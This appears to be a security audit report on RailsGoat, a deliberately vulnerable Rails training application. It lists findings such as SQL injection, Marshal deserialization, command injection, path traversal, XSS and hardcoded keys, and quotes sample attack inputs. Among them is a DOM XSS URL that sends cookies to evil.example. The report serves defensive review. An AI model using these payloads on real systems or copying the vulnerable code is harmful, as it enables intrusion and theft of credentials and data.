
## Dockerfile



### [MEDIUM] Container process runs as root by default
- **File**: `Dockerfile:1`
- **CWE**: CWE-250
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The Dockerfile never creates or switches to a non-root user, so the application process inherits root privileges from the base image. If an attacker achieves code execution in the application, they operate as root inside the container, which increases the likelihood of data exposure, filesystem tampering, credential access, and potential privilege escalation paths to the host.

## app/controllers/admin_controller.rb



### CRITICAL Broken access control: admin authorization bypass via client-controlled admin_id
- **File**: `app/controllers/admin_controller.rb:3`
- **CWE**: CWE-862
- **Evidence**:
```
before_action :administrative, if: :admin_param, except: [:get_user]
```
- **Explanation**: The `administrative` authorization callback is only run when `admin_param` returns true. `admin_param` is defined as `params[:admin_id] != "1"`, so an attacker can bypass the admin authorization check by sending `admin_id=1` in the request. This makes admin-only actions such as `dashboard`, `analytics`, `get_all_users`, `update_user`, and `delete_user` reachable without the required admin check. Additionally, `get_user` is always excluded from the `administrative` callback and directly loads a user by attacker-supplied `admin_id`, allowing unauthorized access to user records.

### CRITICAL Mass assignment allowing privilege escalation
- **File**: `app/controllers/admin_controller.rb:39`
- **CWE**: CWE-269
- **Evidence**:
```
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

# Filter out password fields if blank to avoid validation errors
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
```
- **Explanation**: The controller converts the entire user-supplied `params[:user]` hash into an unsafe hash and passes it directly to `User#update` without strong parameters or an attribute allowlist. An attacker who can reach `update_user` can set arbitrary model attributes, including sensitive or privileged fields such as `admin`, `password`, `email`, or `id`, by sending values like `user[admin]=true` or `user[password]=attacker`. This can lead to privilege escalation, account takeover, or corruption of user data.

## app/controllers/api/v1/mobile_controller.rb



### [CRITICAL] Unauthenticated arbitrary model data disclosure
- **File**: `app/controllers/api/v1/mobile_controller.rb:10`
- **CWE**: CWE-639
- **Evidence**:
```
model = params[:class].classify.constantize
respond_with model.find(params[:id]).to_json
```
- **Explanation**: The controller disables the `authenticated` filter (line 3) and only checks for a mobile-like User-Agent or a session flag (lines 26-31), which an attacker can trivially satisfy. Because `params[:class]` is passed directly to `classify.constantize` without an allowlist, an unauthenticated attacker can specify any constant/model (e.g. `class=User`) and retrieve a specific record via `show` or, in `index`, the entire table via `model.all.to_json`. This exposes arbitrary application data, potentially including sensitive attributes serialized by `to_json`, and can also enable denial of service by forcing large result sets.

## app/controllers/application_controller.rb



## app/controllers/benefit_forms_controller.rb



### [CRITICAL] Arbitrary file disclosure via path traversal
- **File**: `app/controllers/benefit_forms_controller.rb:11`
- **CWE**: CWE-22
- **Evidence**:
```
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: The `name` parameter is used directly as a filesystem path, and `type` selects the class used to construct the file object. An attacker can request `type=String` or `type=File` with `name=/etc/passwd` or `name=../../config/database.yml`, causing `send_file` to return arbitrary files from the server. This leads to sensitive data disclosure and can expose credentials or source code.

### [HIGH] Broken access control: unscoped listing and download of uploaded files
- **File**: `app/controllers/benefit_forms_controller.rb:71`
- **CWE**: CWE-862
- **Evidence**:
```
data_path = Rails.root.join("public", "data")
@uploaded_files = Dir.glob("#{data_path}/*").reject { |f| File.directory?(f) || File.basename(f) == '.gitkeep' }.map do |file|
```
- **Explanation**: The controller lists every file in `public/data` without filtering by `current_user`, and the `download` action accepts an arbitrary file name from the same location. Because the route includes `user_id` but the controller never enforces ownership, any authenticated user can enumerate and download other users' benefit forms. Storing these files under `public/` also makes them potentially directly accessible by the web server.

## app/controllers/password_resets_controller.rb



### CRITICAL Insecure deserialization
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```
      user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The unauthenticated `reset_password` action deserializes a Base64-encoded Ruby object supplied by the client. `Marshal.load` can instantiate arbitrary objects and execute code during deserialization, allowing an attacker to achieve remote code execution or corrupt application state.

### CRITICAL Missing authorization in password reset
- **File**: `app/controllers/password_resets_controller.rb:5`
- **CWE**: CWE-862
- **Evidence**:
```
  def reset_password
    user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?

    if user && params[:password] && params[:confirm_password] && params[:password] == params[:confirm_password]
      user.password = params[:password]
      user.save!
```
- **Explanation**: The action changes a user's password without validating the password reset token or any other authorization context. An attacker who can supply a serialized User object (for example via a manipulated reset form, a forged token flow, or a crafted Marshal payload) can reset arbitrary accounts.

### CRITICAL Predictable password reset token
- **File**: `app/controllers/password_resets_controller.rb:47`
- **CWE**: CWE-330
- **Evidence**:
```
  def generate_token(id, email)
    hash = Digest::MD5.hexdigest(email)
    "#{id}-#{hash}"
  end
```
- **Explanation**: The reset token is derived deterministically from the user ID and MD5 of the email address, with no secret, randomness, expiry, or revocation. An attacker who knows or enumerates a valid email and user ID can forge a valid token and initiate a password reset, leading to account takeover.

### MEDIUM Cross-site scripting via unsafe flash message
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```
        flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: User-controlled `params[:email]` is interpolated into a flash message and explicitly marked safe. When the flash is rendered, injected HTML/JavaScript can execute in the browser. An attacker can submit a malicious email value and, if the victim is induced to trigger the request or the flash is rendered in the victim's session, steal session cookies or perform actions.

### LOW User enumeration via password reset responses
- **File**: `app/controllers/password_resets_controller.rb:32`
- **CWE**: CWE-204
- **Evidence**:
```
    if @user && password_reset_mailer(@user)
      flash[:success] = "Password reset email sent to #{params[:email]}"
      redirect_to :login
    else
      flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
    end
```
- **Explanation**: The controller returns different messages depending on whether the email exists. An attacker can enumerate valid account email addresses, which facilitates credential stuffing and forging the predictable reset tokens.

## app/controllers/pay_controller.rb



### HIGH Insecure direct object reference in Pay#destroy
- **File**: `app/controllers/pay_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```
pay = Pay.find_by_id(params[:id])
if pay.present? and pay.destroy
```
- **Explanation**: The action looks up a `Pay` record solely by a user-supplied `id` and destroys it without verifying that the record belongs to `current_user`. An authenticated attacker can enumerate or guess ids and delete other users' direct-deposit/payment records, causing data loss and financial disruption.

### HIGH Missing authorization for decryption of sensitive values
- **File**: `app/controllers/pay_controller.rb:39`
- **CWE**: CWE-862
- **Evidence**:
```
decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
respond_to do |format|
  format.json { render json: {account_num: decrypted || "No Data" } }
end
```
- **Explanation**: The endpoint accepts an arbitrary ciphertext from the client and returns the decrypted bank account number without checking that the ciphertext belongs to `current_user`. Any user who can obtain or submit a valid ciphertext (for example from logs, backups, error output, or other records) can use this as a decryption oracle to expose sensitive financial data.

## app/controllers/sessions_controller.rb



### [MEDIUM] Open redirect via user-supplied URL parameter
- **File**: `app/controllers/sessions_controller.rb:26`
- **CWE**: CWE-601
- **Evidence**:
```
path = params[:url].present? ? params[:url] : home_dashboard_index_path
      begin
        # Normalize the email address, why not
        user = User.authenticate(params[:email].to_s.strip.downcase, params[:password])
      rescue RuntimeError => e
        # don't do ANYTHING
      end

      if user
        if params[:remember_me]
          cookies.permanent[:auth_token] = user.auth_token
        else
          session[:user_id] = user.id
        end
        redirect_to path
```
- **Explanation**: The controller uses the untrusted `params[:url]` value directly as the post-login redirect target. An attacker can supply a full external URL, such as `https://evil.example`, or a protocol-relative URL such as `//evil.example`, and after successful authentication the user is redirected to the attacker-controlled destination. This enables phishing, credential harvesting, or other social-engineering attacks against authenticated users.

## app/controllers/tutorials_controller.rb



## app/controllers/users_controller.rb



### CRITICAL SQL injection in update action
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The `params[:user][:id]` value is interpolated directly into a SQL query. An authenticated attacker can supply a crafted value such as `1 OR 1=1 --` or other SQL injection payloads to manipulate the query, potentially selecting unintended users, extracting data, or causing database errors. In this action, the selected user is then updated, so the injection can be used to bypass intended record selection and modify arbitrary records.

### CRITICAL Broken access control / IDOR in update action
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
```
- **Explanation**: The `update` action loads a user based on an attacker-controlled `params[:user][:id]` and does not verify that the record belongs to `current_user`. Any authenticated user can therefore modify arbitrary user accounts, including sensitive fields such as `email` and `admin`, enabling account takeover or privilege escalation.

### CRITICAL Mass assignment via permit! in user_params
- **File**: `app/controllers/users_controller.rb:50`
- **CWE**: CWE-915
- **Evidence**:
```
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `user_params` is used when creating a new user in the `create` action. Using `permit!` allows all user attributes to be mass-assigned, including protected fields such as `admin`. An attacker can register with a payload such as `user[admin]=true` to create an account with elevated privileges.

### CRITICAL Mass assignment of admin in user_params_without_password
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-915
- **Evidence**:
```
def user_params_without_password
  params.require(:user).permit(:email, :admin, :first_name, :last_name)
end
```
- **Explanation**: The `update` action permits the `admin` attribute from user input. Combined with the missing authorization check on the target user, an authenticated attacker can set `admin=true` on any user record, directly escalating to administrative access.

## app/controllers/work_info_controller.rb



### [HIGH] Broken access control (IDOR) in user work info lookup
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639
- **Evidence**:
```
      @user = User.find_by(id: params[:user_id])
      if !(@user) || @user.admin
        flash[:error] = "Sorry, no user with that user id exists"
        redirect_to home_dashboard_index_path
      end
```
- **Explanation**: The action loads a `User` record using a client-controlled `user_id` and then proceeds to render the action without verifying that the current user is authorized to view that specific user's work information. An attacker can change `user_id` to another non-admin user's ID and access that user's work info, resulting in unauthorized disclosure of potentially sensitive personal or employment data.

## app/models/benefits.rb



### [CRITICAL] Command injection in backup command
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: The `system` call invokes a shell command with an unescaped, attacker-controlled value from `file.original_filename`. An attacker can supply a filename containing shell metacharacters, such as `a; touch /tmp/pwned` or `$(malicious_command)`, to execute arbitrary commands on the server. This can lead to full remote code execution.

### [CRITICAL] Path traversal / arbitrary file write via uploaded filename
- **File**: `app/models/benefits.rb:6`
- **CWE**: CWE-22
- **Evidence**:
```
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
```
- **Explanation**: The uploaded file’s original filename is concatenated directly into a filesystem path without sanitization. An attacker can use path traversal sequences such as `../../` in `file.original_filename` to write files outside the intended `public/data` directory. This can overwrite application files, configuration files, or other sensitive files, potentially leading to remote code execution or complete compromise of the host.

### [HIGH] Unvalidated file upload to public directory
- **File**: `app/models/benefits.rb:5`
- **CWE**: CWE-434
- **Evidence**:
```
data_path = Rails.root.join("public", "data")
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: The code writes user-supplied file contents directly into `public/data` without validating file type, extension, or content. Because the `public` directory is web-accessible in Rails, an attacker can upload malicious files such as HTML, SVG, or script files. Depending on the web server configuration, this can enable stored cross-site scripting or, if script execution is enabled in `public`, remote code execution.

## app/models/user.rb



### HIGH Insecure password hashing with unsalted MD5
- **File**: `app/models/user.rb:55`
- **CWE**: CWE-327
- **Evidence**:
```
    def hash_password
      if will_save_change_to_password?
        self.password = Digest::MD5.hexdigest(self.password)
      end
    end
```
- **Explanation**: Passwords are stored as unsalted MD5 digests. MD5 is fast and cryptographically broken, so an attacker who obtains the database can crack or rainbow-table the hashes offline. `authenticate` also compares MD5 digests (line 45), so all stored credentials are weak. Impact: credential compromise and account takeover.

### MEDIUM Weak password validation allows empty or short passwords
- **File**: `app/models/user.rb:5`
- **CWE**: CWE-521
- **Evidence**:
```
    validates :password, presence: true,
                         confirmation: true,
                         length: {within: 6..40},
                         on: :create,
                         if: :password
```
- **Explanation**: The validations are skipped when `password` is nil and are only applied on create. Any update path that permits `password` can set an empty or short password; `hash_password` will store its MD5 and `authenticate` will accept it. The minimum length of 6 is also weak. Impact: weak credentials and possible account takeover if password updates are exposed.

### LOW User enumeration via differing authentication errors
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204
- **Evidence**:
```
      raise "#{email} doesn't exist!" if !(user)
      if user.password == Digest::MD5.hexdigest(password)
        auth = user
      else
        raise "Incorrect Password!"
      end
```
- **Explanation**: The authentication method raises different exceptions for unknown email and wrong password. If these messages are exposed to the client or logs, an attacker can enumerate valid email addresses. Impact: targeted phishing, credential stuffing, and account takeover.

## app/models/work_info.rb



### [HIGH] Sensitive SSN stored in cleartext because encryption callback is disabled
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```
#before_save :encrypt_ssn
```
- **Explanation**: The model defines `encrypt_ssn` to replace `SSN` with `encrypted_ssn`, but the `before_save` callback is commented out. When a `WorkInfo` record is saved with an `SSN` value, the code does not enforce encryption, so the full SSN can be persisted in cleartext. An attacker with database, backup, or ORM-level access can then read highly sensitive SSNs.

### [MEDIUM] Unauthenticated CBC encryption of SSN
- **File**: `app/models/work_info.rb:21`
- **CWE**: CWE-327
- **Evidence**:
```
def decrypt_ssn
  aes = OpenSSL::Cipher.new(cipher_type)
  aes.decrypt
  aes.key = key[0..31]
  aes.iv = iv if iv != nil
  aes.update(self.encrypted_ssn) + aes.final
end
```
- **Explanation**: AES-CBC is used without an integrity check such as HMAC or an AEAD mode. An attacker who can modify `encrypted_ssn` or trigger decryption of attacker-controlled ciphertext can alter the decrypted SSN or exploit padding-oracle error differences to recover plaintext. Use AES-GCM or encrypt-then-MAC and verify authenticity before returning the plaintext.

## app/views/layouts/shared/_header.html.erb



### HIGH Stored XSS via html_safe on user-controlled first_name
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `html_safe` disables Rails output escaping for `current_user.first_name`. If an attacker can control this value (e.g., during registration or profile update), they can inject HTML/JavaScript such as `<img src=x onerror=...>` or `<script>` content. When the authenticated header is rendered, the injected markup executes in the user's browser, allowing session theft, authenticated actions, data exfiltration, or account compromise.

## app/views/sessions/new.html.erb



### [HIGH] DOM-based cross-site scripting via URL hash parameter
- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```
document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
```
- **Explanation**: `paramValue` is derived from `location.hash`, split on `=`, and decoded with `decodeURIComponent` without any sanitization or output encoding. An attacker can craft a URL such as `/sessions/new#x=</div><script>fetch('https://evil.example/?c='+document.cookie)</script>` and get a victim to open it. The unsanitized value is injected into the DOM via `document.write`, allowing script execution in the victim’s browser and potentially leading to credential theft, session hijacking, or authenticated actions.

## config/initializers/constants.rb



### [MEDIUM] Hardcoded cryptographic salt
- **File**: `config/initializers/constants.rb:2`
- **CWE**: CWE-330
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"
```
- **Explanation**: The salt used for access tokens is hardcoded in source code. Anyone with access to the repository can reuse the same salt, reducing the entropy of generated tokens and making token derivation predictable or reproducible. It should be generated securely and stored outside code, such as in an environment variable or secret store.

### [HIGH] Hardcoded initialization vector
- **File**: `config/initializers/constants.rb:4`
- **CWE**: CWE-329
- **Evidence**:
```
RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: A fixed initialization vector is hardcoded and likely reused for encryption operations. In cipher modes such as CBC or CTR, reusing the same IV with the same key can leak plaintext patterns and weaken confidentiality. The IV should be randomly generated for each encryption operation and stored or transmitted with the ciphertext.

## config/initializers/key.rb



### [HIGH] Hardcoded cryptographic key
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-321
- **Evidence**:
```
KEY = "123456789101112123456789101112123456789101112"
```
- **Explanation**: The application defines a secret/key as a literal value in source code. Anyone with access to the repository, source package, backup, or non-production environment can obtain this key and use it to decrypt, forge, or authenticate data protected by that key. Secrets should be loaded from a secure external secret store or environment variable, and any exposed key should be rotated.

## config/initializers/session_store.rb



### [MEDIUM] Session cookie missing HttpOnly flag
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is explicitly configured with `httponly: false`, allowing client-side JavaScript to read the session cookie. If an attacker can execute arbitrary JavaScript in the user's browser, such as through a cross-site scripting vulnerability, they can exfiltrate the session cookie via `document.cookie` and hijack the victim's authenticated session.

## openshift-configs/Dockerfile



### [MEDIUM] Outdated Base Image
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: The image is built from an end-of-life Ruby 2.6.5 base image. Such an image is likely to contain unpatched vulnerabilities in Ruby, system packages, and bundled libraries. An attacker who can exploit a known vulnerability in the application, a dependency, or the base OS could compromise the container and potentially access secrets or mounted volumes.

### [MEDIUM] Container Runs as Root
- **File**: `openshift-configs/Dockerfile:9`
- **CWE**: CWE-250
- **Evidence**:
```
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: The Dockerfile does not define a USER instruction, so the container process runs as root by default. If the image is run as root, a vulnerability in the Ruby application, a gem, or the base image could give an attacker root-level control inside the container, increasing the impact of compromise and the risk of container escape or secret access.
